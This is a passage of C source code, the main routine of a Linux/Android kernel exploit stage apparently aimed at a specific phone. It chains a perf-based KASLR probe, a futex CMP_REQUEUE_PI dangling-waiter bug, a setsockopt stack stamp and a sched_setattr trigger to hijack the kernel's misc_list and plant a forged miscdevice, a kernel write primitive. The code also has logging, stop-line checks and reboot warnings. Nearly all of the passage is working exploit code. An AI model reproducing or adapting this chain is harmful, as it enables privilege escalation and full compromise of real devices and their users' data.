    g3_geo_from_base(&g, 0xFFFFFFC000000000ULL, 0xFFFFFF8009EAA860ULL, G3_DEV_MINOR);
    g3_build(&g, buf);
    printf("# y7s G3 window: W=%#llx  (264 bytes, waiter domain [0x90,0xd8))\n",
           (unsigned long long)g.W);
    printf("%-6s %-4s %-18s %-28s %s\n", "off", "w", "value", "field", "note");
    for (i = 0; i < G3_NSLOTS; i++) {
        uint64_t v = g3_slot_value(&g, &g3_slots[i]);
        printf("%#06x %-4u %#018llx %-28s %s\n", g3_slots[i].off,
               g3_slots[i].width, (unsigned long long)v,
               g3_slots[i].field, g3_slots[i].note);
    }
    printf("# poison: %s\n#         %s\n#         %s\n#         %s\n",
           g3_poison_note(0), g3_poison_note(1), g3_poison_note(2),
           g3_poison_note(3));
}

/* ------------------------------------------------------------------ */
/* main                                                               */
/* ------------------------------------------------------------------ */
static void usage(const char *argv0)
{
    printf("usage: %s [--selftest] [--dump-layout] [--probe-only] [--log PATH]\n"
           "          [--wait-ms N]\n"
           "  --selftest      check the G3 layout table only (no syscalls)\n"
           "  --dump-layout   print the byte table (no syscalls)\n"
           "  --probe-only    perf KASLR + stack-base probe only (no futex, no\n"
           "                  stamp, nothing consumable) - U1 bring-up gate\n"
           "  --log PATH      evidence log (default %s)\n"
           "  --wait-ms N     park-heartbeat interval, default 60000\n",
           argv0, G3_LOG_DEFAULT);
}

int main(int argc, char **argv)
{
    const char *logpath = G3_LOG_DEFAULT;
    int wait_ms = 60000;
    int i, rc;
    int probe_only = 0;
    pthread_t vic, own;
    long ret;
    int tries;
    struct g3_probe baseline, forged;
    int fd = -1;

    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--selftest")) return selftest();
        if (!strcmp(argv[i], "--dump-layout")) { dump_layout(); return 0; }
        if (!strcmp(argv[i], "--probe-only")) { probe_only = 1; continue; }
        if (!strcmp(argv[i], "--log") && i + 1 < argc) { logpath = argv[++i]; continue; }
        if (!strcmp(argv[i], "--wait-ms") && i + 1 < argc) { wait_ms = atoi(argv[++i]); continue; }
        if (!strcmp(argv[i], "--help") || !strcmp(argv[i], "-h")) { usage(argv[0]); return 0; }
        usage(argv[0]);
        return 2;
    }

    setvbuf(stderr, NULL, _IONBF, 0);
    lg("Y7s G3 stage (misc_list RB-8 write primitive) — STATIC-DESIGNED, "
       "canary-gated\n");
    lg("  STOP-LINE: <=%d requeue tries, <=%d ms stamp wait, %d ms probe cap;\n"
       "  abort before stamp on ANY gate failure; NEVER re-run on a failed boot;\n"
       "  terminal HIT state = misc_list hijacked -> REBOOT IMMEDIATELY after.\n",
       ROUTE_TRIES, STAMP_WAIT_MS, KSP_WALL_MS);

    g_log = fopen(logpath, "a");
    if (!g_log) lg("[log] %s not writable (errno=%d) — terminal only\n", logpath, errno);

    /* pure userspace layout self-check before touching anything */
    {
        struct g3_geo g;
        unsigned char b[G3_W_SIZE];
        const char *why = "";
        g3_geo_from_base(&g, 0xFFFFFFC000000000ULL, 0xFFFFFF8009EAA860ULL, G3_DEV_MINOR);
        g3_build(&g, b);
        if (g3_verify(&g, b, &why) != 0) {
            lg("[main] layout self-check failed (%s) — refuse to run\n", why);
            return 3;
        }
    }

    /* [0] KASLR */
    if (perf_kaslr_probe(0) < 0) {
        lg("[main] KASLR unresolved — abort before any futex staging\n");
        return 1;
    }
    if (probe_only) {
        void *retv = NULL;
        pthread_t pt;
        if (pthread_create(&pt, NULL, probe_only_thread, NULL) != 0) {
            lg("[probe-only] pthread_create failed\n");
            return 8;
        }
        pthread_join(pt, &retv);
        lg_sync();
        return retv == NULL ? 0 : 8;
    }
    /* provisional only: setsp_probe() re-calibrates the slide and the victim
     * recomputes A from it before any forging happens. */
    g_misc_list = Y7S_MISC_LIST_HEAD + g_slide;
    lg("[main] provisional slide=%#llx A=%#llx (the victim re-calibrates)\n",
       (unsigned long long)g_slide, (unsigned long long)g_misc_list);

    /* baseline behaviour of the real device, same boot, before the hijack */
    memset(&baseline, 0, sizeof(baseline));
    fd = open(G3_DEV_NODE, O_RDWR | O_CLOEXEC);
    if (fd < 0) {
        lg("[main] open %s errno=%d — cannot take a baseline, abort\n",
           G3_DEV_NODE, errno);
        return 1;
    }
    g3_probe_fd(fd, &baseline);
    g3_probe_print("baseline-real", &baseline);
    close(fd);

    /* [0] threads start; the victim measures the window FIRST and then waits
     * for main to re-derive it, so the geometry handshake must complete before
     * main blocks on any staging signal (otherwise both sides wait forever). */
    pthread_create(&vic, NULL, victim_thread, NULL);
    pthread_create(&own, NULL, owner_thread, NULL);

    /* [2]+[3] geometry handshake, then the one stamp ----------------------- */
    {
        uint64_t t0 = mono_ms();
        while (atomic_load(&g_geo_pub) == 0 && atomic_load(&g_stamp_done) == 0) {
            if (mono_ms() - t0 > (uint64_t)KSP_WALL_MS + 5000ULL) {
                lg("[main] STOP-LINE: victim never published a geometry\n");
                atomic_store(&g_geo_verdict, -1);
                lg_sync();
                return 6;
            }
            usleep(2000);
        }
    }
    {
        const char *why = "";
        unsigned char b[G3_W_SIZE];
        if (atomic_load(&g_geo_pub) != 1) {
            lg("[main] no geometry published (stamp_done=%d) - nothing stamped\n",
               atomic_load(&g_stamp_done));
            lg_sync();
            return 5;
        }
        g3_build(&g_geo, b);
        if (g3_verify(&g_geo, b, &why) != 0) {
            lg("[main] SECOND-PATH GEOMETRY CHECK FAILED (%s) -> reject, "
               "nothing gets stamped\n", why);
            atomic_store(&g_geo_verdict, -1);
            lg_sync();
            return 6;
        }
        lg("[main] second-path geometry check ok (W=%#llx R=%#llx T=%#llx)\n",
           (unsigned long long)g_geo.W, (unsigned long long)g_geo.R,
           (unsigned long long)g_geo.T);
        atomic_store(&g_geo_verdict, 1);
    }

    /* [1] then the futex staging, which the victim starts on approval ---- */
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_armed))
        usleep(1000);
    usleep(250000);

    ret = -1;
    for (tries = 1; tries <= ROUTE_TRIES; tries++) {
        int eno;
        errno = 0;
        ret = futex_op(&f_wait, OP_PRIV(FUTEX_CMP_REQUEUE_PI), 1, (void *)1,
                       &f_pi_target, 0);
        eno = errno;
        if (ret < 0 && eno == EDEADLK) {
            lg("[route] GhostLock EDEADLK at try=%d\n", tries);
            atomic_store(&requeue_complete, 1);
            (void)futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
            break;
        }
        if (ret > 0) {
            lg("[route] clean requeue ret=%ld - no dangling waiter, abort "
               "(no stamp, nothing consumed)\n", ret);
            break;
        }
        if (eno != EAGAIN && eno != ETIMEDOUT && eno != 0) break;
        usleep(5000);
    }
    if (tries > ROUTE_TRIES || atomic_load(&requeue_complete) != 1) {
        lg("[route] STOP-LINE: no EDEADLK within %d tries (ret=%ld errno=%d)\n",
           ROUTE_TRIES, ret, errno);
        atomic_store(&requeue_complete, -1);
        f_wait = 1;
        (void)futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
        lg_sync();
        return 4;
    }

    /* wait for the stamp -------------------------------------------------- */
    {
        uint64_t t0 = mono_ms();
        while (atomic_load(&g_stamp_done) == 0) {
            if (mono_ms() - t0 > STAMP_WAIT_MS) {
                lg("[main] STOP-LINE: stamp not published within %d ms\n",
                   STAMP_WAIT_MS);
                atomic_store(&g_stamp_done, 2);
                break;
            }
            usleep(2000);
        }
    }
    lg("[stamp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
       atomic_load(&g_stamp_rc), atomic_load(&g_stamp_errno), EADDRNOTAVAIL);
    if (atomic_load(&g_stamp_done) != 1) {
        lg("[main] stamp gate failed (%d) - abort, nothing consumed; the window "
           "is inert unless someone sched_setsattr()s the victim\n",
           atomic_load(&g_stamp_done));
        lg_sync();
        return 5;
    }

    /* [4] trigger --------------------------------------------------------- */
    {
        struct {
            uint32_t size;
            uint32_t sched_policy;
            uint64_t sched_flags;
            int32_t  sched_nice;
            uint32_t sched_priority;
            uint64_t sched_runtime;
            uint64_t sched_deadline;
            uint64_t sched_period;
        } attr;
        int tid = atomic_load(&g_victim_tid);
        memset(&attr, 0, sizeof(attr));
        attr.size = (uint32_t)sizeof(attr);
        attr.sched_policy = SCHED_NORMAL;   /* 0 -> task->prio becomes 120 */
        errno = 0;
        rc = (int)syscall(__NR_sched_setattr, tid, &attr, 0);
        lg("[trigger] sched_setattr(tid=%d, NORMAL) rc=%d errno=%d "
           "(expect rc=0)\n", tid, rc, errno);
        if (rc != 0) {
            lg("[trigger] rejected by the kernel — the chain never ran, "
               "misc_list untouched, nothing consumed\n");
            lg_sync();
            return 7;
        }
    }

    /* [5] observe --------------------------------------------------------- */
    memset(&forged, 0, sizeof(forged));
    fd = open(G3_DEV_NODE, O_RDWR | O_CLOEXEC);
    if (fd < 0) {
        lg("[open] %s errno=%d (unexpected: the walk should still succeed, "
           "the real entry is only bypassed)\n", G3_DEV_NODE, errno);
        lg("[verdict] MISS (open failed)\n");
        lg_sync();
        for (;;) { sleep(1); }
    }
    lg("[open] fd=%d (f_op is the forged table if the walk was hijacked)\n", fd);
    g3_probe_fd(fd, &forged);
    g3_probe_print("forged", &forged);

    /* close is safe by construction: flush/release/fasync slots are 0 */
    close(fd);

    {
        /* The discriminator is the ioctl errno and nothing else.
         * In this geometry fops.mmap lands on waiter.tree.rb_right (0x98), so
         * mmap() must NEVER be issued on the forged fd: do_mmap would follow
         * f_op->mmap and BLR into the window.  vfs_ioctl with
         * f_op->unlocked_ioctl == 0 returns -ENOTTY before any driver code,
         * while the real ion device answers -EINVAL for the same command
         * (both frozen in the dumps directory, run.out of g3_run2). */
        int hit_ioctl = (forged.ioctl_err == ENOTTY &&
                         baseline.ioctl_err != ENOTTY);
        int hit = hit_ioctl;
        lg("[verdict] %s  (ioctl:%d%s  read:%d lseek:%d)\n", hit ? "HIT" : "MISS",
           forged.ioctl_err,
           hit_ioctl ? " =-ENOTTY vs real ion -EINVAL: decisive" : "",
           forged.read_err, forged.lseek_err);
        if (hit) {
            lg("[verdict] the forged miscdevice is live: misc_list.head.next = "
               "%#llx (R), list.next = %#llx (A-8)\n",
               (unsigned long long)g_geo.R, (unsigned long long)g_geo.pc);
            lg("[verdict] TERMINAL STATE. Reboot the device NOW "
               "(scripts/y7adb.sh reboot). Do not run another kernel "
               "experiment on this boot.\n");
        } else {
            lg("[verdict] no forged fops observed: either the erase did not "
               "happen or the geometry is off. Do NOT retry on this boot; "
               "pull pstore and diff against notes/G3-DESIGN-Y7S.md §7.\n");
        }
        lg_sync();
    }

    /* park: keeps the victim's window (and therefore the forged table) alive
     * while the operator reboots.  The victim itself never enters the kernel.
     * Do NOT kill this process while the forged miscdevice may still be
     * reachable: freeing the parked stack turns misc_list.head.next into a
     * dangling stack pointer.  Reboot instead. */
    lg("[park] parked; heartbeat every %d ms. Reboot the device; do not kill "
       "this process while a forge may be live.\n", wait_ms);
    for (;;) {
        sleep((unsigned)(wait_ms / 1000 > 0 ? wait_ms / 1000 : 1));
        lg("[park] alive; reboot when the verdict is recorded\n");
        lg_sync();
    }
    return 0;
}
